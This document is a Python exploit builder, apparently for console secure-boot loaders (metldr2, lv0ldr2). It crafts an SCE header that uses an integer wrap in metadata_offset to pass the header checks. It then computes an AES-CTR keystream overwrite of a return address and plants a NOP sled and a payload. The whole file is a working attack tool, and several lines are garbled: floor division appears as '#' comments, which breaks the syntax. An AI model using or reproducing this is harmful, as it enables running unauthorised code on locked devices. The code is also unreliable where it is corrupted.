#!/usr/bin/env python3
# sigfault v1.0.0
#
# Mae'r Cymraeg yn iaith gwreiddiol Cymru
#
# Mae Cymraeg yn diddorol iawn ac mae'r cyfrifiadur wedi siarad yn naturiol
#
# Nadolig Llawen
#
# sagemono 2026
#
# https://sage.derg.lol/2026/sigfault/
# 
# Written by Claude

"""
usage: wrap_header.py [--lv0ldr2] <body> <search program or its output> <payload bin> <out header> [threads]
"""
import hashlib
import struct
import subprocess
import sys

TARGETS = {
    'metldr2': dict(frames=(0x40, 0x50, 0x40, 0x80, 0xD0, 0x20), part_area=0xFDD0,
                    old_lr=0x00001B44, key_at=0xD750, iv_at=0xD770, body_len=63712),
    'lv0ldr2': dict(frames=(0x30, 0x60, 0x1F0, 0x00, 0xE0, 0x20), part_area=0x30640,
                    old_lr=0x00002F2C, key_at=0x23330, iv_at=0x23350, body_len=196528),
}
TARGET = 'lv0ldr2' if '--lv0ldr2' in sys.argv else 'metldr2'
sys.argv = [a for a in sys.argv if a != '--lv0ldr2']
_t = TARGETS[TARGET]

STACK_BASE = 0x3DFA0
FRAMES = _t['frames']
PART_AREA = _t['part_area']
BASE = PART_AREA + 0x50
OLD_LR = _t['old_lr']
KEY_AT, IV_AT = _t['key_at'], _t['iv_at']
BODY_LEN = _t['body_len']
AES_CTR_FRAME = 0x2E0
STAGING = 0x3E000
HEADER_LEN = 0x800

SLED_AT = 0x40
PAYLOAD_OFF = HEADER_LEN - 64
PAYLOAD_AT = STAGING + PAYLOAD_OFF - 32
SLED_FROM = STAGING + SLED_AT - 32
LAND_AT = STAGING + 0x400
NOP = 0x40200000
METADATA_OFFSET = 0xFFFFFFF0
NRK = 11

SBOX = [0] * 256

def _init_sbox():
    p = q = 1
    while True:
        p = p ^ ((p << 1) & 0xFF) ^ (0x1B if p & 0x80 else 0)
        q ^= (q << 1) & 0xFF
        q ^= (q << 2) & 0xFF
        q ^= (q << 4) & 0xFF
        q &= 0xFF
        if q & 0x80:
            q ^= 0x09
        x = q ^ (q << 1) ^ (q << 2) ^ (q << 3) ^ (q << 4)
        SBOX[p] = (x ^ (x >> 8) ^ 0x63) & 0xFF
        if p == 1:
            break
    SBOX[0] = 0x63

_init_sbox()

def _xt(a):
    a <<= 1
    return (a ^ 0x1B) & 0xFF if a & 0x100 else a

def _mul(a, b):
    r = 0
    while b:
        if b & 1:
            r ^= a
        a = _xt(a)
        b >>= 1
    return r

def expand(key):
    nk = len(key) # 4
    nr = nk + 6
    w = [list(key[4 * i:4 * i + 4]) for i in range(nk)]
    rcon = 1
    for i in range(nk, 4 * (nr + 1)):
        t = list(w[i - 1])
        if i % nk == 0:
            t = t[1:] + t[:1]
            t = [SBOX[b] for b in t]
            t[0] ^= rcon
            rcon = _xt(rcon)
        elif nk > 6 and i % nk == 4:
            t = [SBOX[b] for b in t]
        w.append([a ^ b for a, b in zip(w[i - nk], t)])
    return [bytes(sum((w[4 * r + c] for c in range(4)), [])) for r in range(nr + 1)], nr

def enc_block(rk, nr, block):
    """one encryption with the round keys it is given, as aes_encrypt8 does"""
    s = [block[i] ^ rk[0][i] for i in range(16)]

    def sub():
        for i in range(16):
            s[i] = SBOX[s[i]]

    def shift():
        t = s[:]
        for c in range(4):
            for i in range(4):
                s[4 * c + i] = t[4 * ((c + i) % 4) + i]

    def mix():
        t = s[:]
        for c in range(4):
            a = t[4 * c:4 * c + 4]
            s[4 * c + 0] = _mul(a[0], 2) ^ _mul(a[1], 3) ^ a[2] ^ a[3]
            s[4 * c + 1] = a[0] ^ _mul(a[1], 2) ^ _mul(a[2], 3) ^ a[3]
            s[4 * c + 2] = a[0] ^ a[1] ^ _mul(a[2], 2) ^ _mul(a[3], 3)
            s[4 * c + 3] = _mul(a[0], 3) ^ a[1] ^ a[2] ^ _mul(a[3], 2)

    for r in range(1, nr):
        sub()
        shift()
        mix()
        for i in range(16):
            s[i] ^= rk[r][i]
    sub()
    shift()
    for i in range(16):
        s[i] ^= rk[nr][i]
    return bytes(s)

def cbc_dec(key, iv, data):
    """aes_cbc_decrypt: D(C_i) ^ C_{i-1}, in place"""
    rk, nr = expand(key)
    inv = [0] * 256
    for i, v in enumerate(SBOX):
        inv[v] = i

    def dec_block(block):
        s = [block[i] ^ rk[nr][i] for i in range(16)]

        def inv_shift():
            t = s[:]
            for c in range(4):
                for i in range(4):
                    s[4 * ((c + i) % 4) + i] = t[4 * c + i]

        def inv_mix():
            t = s[:]
            for c in range(4):
                a = t[4 * c:4 * c + 4]
                s[4 * c + 0] = _mul(a[0], 14) ^ _mul(a[1], 11) ^ _mul(a[2], 13) ^ _mul(a[3], 9)
                s[4 * c + 1] = _mul(a[0], 9) ^ _mul(a[1], 14) ^ _mul(a[2], 11) ^ _mul(a[3], 13)
                s[4 * c + 2] = _mul(a[0], 13) ^ _mul(a[1], 9) ^ _mul(a[2], 14) ^ _mul(a[3], 11)
                s[4 * c + 3] = _mul(a[0], 11) ^ _mul(a[1], 13) ^ _mul(a[2], 9) ^ _mul(a[3], 14)

        for r in range(nr - 1, 0, -1):
            inv_shift()
            for i in range(16):
                s[i] = inv[s[i]]
            for i in range(16):
                s[i] ^= rk[r][i]
            inv_mix()
        inv_shift()
        for i in range(16):
            s[i] = inv[s[i]]
        for i in range(16):
            s[i] ^= rk[0][i]
        return bytes(s)

    out = b''
    prev = iv
    for i in range(0, len(data), 16):
        c = data[i:i + 16]
        out += bytes(a ^ b for a, b in zip(dec_block(c), prev))
        prev = c
    return out

def selftest():
    """FIPS-197 appendix C.1 and C.3"""
    rk, nr = expand(bytes(range(16)))
    assert enc_block(rk, nr, bytes.fromhex('00112233445566778899aabbccddeeff')) == \
        bytes.fromhex('69c4e0d86a7b0430d8cdb78070b4c55a')
    k = bytes(range(32))
    rk, nr = expand(k)
    c = enc_block(rk, nr, bytes.fromhex('00112233445566778899aabbccddeeff'))
    assert c == bytes.fromhex('8ea2b7ca516745bfeafc49904b496089')
    assert cbc_dec(k, bytes(16), c) == bytes.fromhex('00112233445566778899aabbccddeeff')

def be32(b):
    return int.from_bytes(b[:4], 'big')

def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def check_sce_header(h):
    """metldr2/src/auth_check.cpp:37-62.  metadata_offset is a u32, so its sum
    with 128 wraps; header_len is a u64 compared with the wrapped sum widened.
    Returns the names of the tests that fail."""
    mo = be32(h[12:16])
    hl = int.from_bytes(h[16:24], 'big')
    wrapped = (mo + 128) & 0xFFFFFFFF
    tests = (
        ('magic', be32(h[0:4]) == 0x53434500),
        ('version', be32(h[4:8]) == 2),
        ('key_revision', not int.from_bytes(h[8:10], 'big') & 0x8000),
        ('type', int.from_bytes(h[10:12], 'big') == 1),
        ('metadata_offset & 15', mo & 15 == 0),
        ('metadata_offset + 128 <= limit', wrapped <= HEADER_LEN),
        ('header_len & 15', hl & 15 == 0),
        ('header_len >= metadata_offset + 128', not hl < wrapped),
        ('header_len <= limit', hl <= HEADER_LEN),
    )
    return [name for name, ok in tests if not ok]

def walk_slot(ctr_key, iv, sp_dec, sp_ctr):
    """The keystream block that lands on aes_ctr's return slot.  Groups are
    eight blocks; a group's eight keystream blocks are computed before any is
    stored (image 0x4278-0x4394), and only the stores into rk reach later
    groups: rk[0..10] sit at S+0x20, the slot at SP_decrypt+0x10."""
    b_ret = (sp_dec + 0x10 - BASE) # 16
    b_rk0 = (sp_ctr + 0x20 - BASE) # 16
    rk = list(expand(ctr_key)[0])
    w3 = int.from_bytes(iv[12:16], 'big')
    slot = None
    for g in range(b_rk0 # 8, b_ret # 8 + 1):
        ks = {}
        for lane in range(8):
            b = 8 * g + lane
            if b_rk0 <= b < b_rk0 + NRK or b == b_ret:
                cb = iv[:12] + ((w3 + b) & 0xFFFFFFFF).to_bytes(4, 'big')
                ks[lane] = enc_block(rk, 10, cb)
        if g == b_ret # 8:
            slot = ks[b_ret % 8]
        for lane, block in ks.items():
            b = 8 * g + lane
            if b_rk0 <= b < b_rk0 + NRK:
                rk[b - b_rk0] = xor(rk[b - b_rk0], block)
    return slot, b_ret, b_rk0

def main(argv):
    if len(argv) not in (5, 6):
        sys.exit(__doc__)
    body_path, search_path, payload_path, out_path = argv[1:5]
    threads = argv[5] if len(argv) == 6 else '1'
    selftest()

    body = open(body_path, 'rb').read()
    if len(body) != BODY_LEN:
        sys.exit('the %s body must be %d bytes (the image as loaded at 0x400)'
                 % (TARGET, BODY_LEN))
    key256 = body[KEY_AT - 0x400:KEY_AT - 0x400 + 32]
    iv256 = body[IV_AT - 0x400:IV_AT - 0x400 + 16]
    payload = open(payload_path, 'rb').read()

    if search_path.endswith('.txt'):
        report = open(search_path).read()
    else:
        report = subprocess.run([search_path, body_path, threads], capture_output=True, text=True).stdout
    fields = dict(line.split(' ', 1) for line in report.splitlines() if ' ' in line)
    words = dict(w.split('=') for w in fields['length'].split())
    data_len = int(words['data_len'], 16)
    search_len = int(words['ctr_len'], 16)
    iv = bytes.fromhex(fields['iv'])
    assert fields['geometry'].split()[0] == 'sp_decrypt=0x%X' % (STACK_BASE - sum(FRAMES))

    c0 = bytes(4) + struct.pack('>I', HEADER_LEN) + struct.pack('>Q', data_len)
    c1 = bytes(16)
    c2 = enc_block(*expand(key256), xor(iv, c1))
    header = bytearray(HEADER_LEN)
    header[0:4] = b'SCE\x00'
    header[4:8] = struct.pack('>I', 2)
    header[8:10] = struct.pack('>H', 0)
    header[10:12] = struct.pack('>H', 1)
    header[12:16] = struct.pack('>I', METADATA_OFFSET)
    header[16:24] = struct.pack('>Q', HEADER_LEN)
    header[0x10:0x20] = c0
    header[0x20:0x30] = c1
    header[0x30:0x40] = c2
    at = PAYLOAD_OFF
    if at + len(payload) > HEADER_LEN:
        sys.exit('the payload does not fit')
    for off in range(SLED_AT, at, 4):
        header[off:off + 4] = struct.pack('>I', NOP)
    header[at:at + len(payload)] = payload

    failed = check_sce_header(header)
    print('check_sce_header: %s' % ('passes all nine tests' if not failed else 'FAILS ' + ', '.join(failed)))
    info = (struct.unpack('>I', header[12:16])[0] + 96) & 0xFFFFFFFF
    p = cbc_dec(key256, iv256, bytes(header[0x10:0x50]))
    p0 = p[0:16]
    end = (be32(p0[4:8]) - info) & 0xFFFFFFFF
    print('re-read: info decrypt at header+0x%X, pass starts at header+0x%X' % (
        (METADATA_OFFSET + 32) & 0xFFFFFFFF, info))
    print('pass length 0x%X (the search had 0x%X): %s, as an int %s' % (
        end, search_len, 'non-negative' if end < 0x80000000 else 'NEGATIVE, aes_ctr would refuse',
        'matches' if end == search_len else 'DOES NOT MATCH'))
    sp_dec = STACK_BASE - sum(FRAMES)
    sp_ctr = sp_dec - AES_CTR_FRAME
    lo = (sp_dec + 0x20) - BASE
    hi = STAGING - BASE
    print('window for the length: 0x%X..0x%X (through the return slot, stopping at 0x%X): %s' % (
        lo, hi, STAGING, 'inside' if lo <= end <= hi else 'OUTSIDE'))
    slot, b_ret, b_rk0 = walk_slot(p0[0:16], p[32:48], sp_dec, sp_ctr)
    new = xor(struct.pack('>I', OLD_LR) + bytes(12), slot)
    landed = be32(new)
    in_sled = SLED_FROM <= landed < PAYLOAD_AT and landed % 4 == 0
    ok = landed == LAND_AT and not failed and end == search_len and lo <= end <= hi
    print('walk: rk blocks %d..%d, return slot block %d (0x%X), first word after the walk 0x%08X: %s' % (
        b_rk0, b_rk0 + NRK - 1, b_ret, sp_dec + 0x10, landed,
        'lands at the aim point' if landed == LAND_AT
        else ('lands in the sled' if in_sled else 'MISSES the sled')))
    print('sled 0x%X..0x%X, payload 0x%X..0x%X, aim 0x%X: a build whose call site differs from '
          '0x%X in the low 11 bits still lands inside' % (
              SLED_FROM, PAYLOAD_AT - 1, PAYLOAD_AT, PAYLOAD_AT + len(payload) - 1,
              LAND_AT, OLD_LR))
    if not ok:
        sys.exit('refusing to write: the checks failed')
    open(out_path, 'wb').write(header)
    print('wrote %s: %d bytes, sha256 %s, payload %d bytes at header offset 0x%X' % (
        out_path, len(header), hashlib.sha256(header).hexdigest(), len(payload), at))

if __name__ == '__main__':
    main(sys.argv)
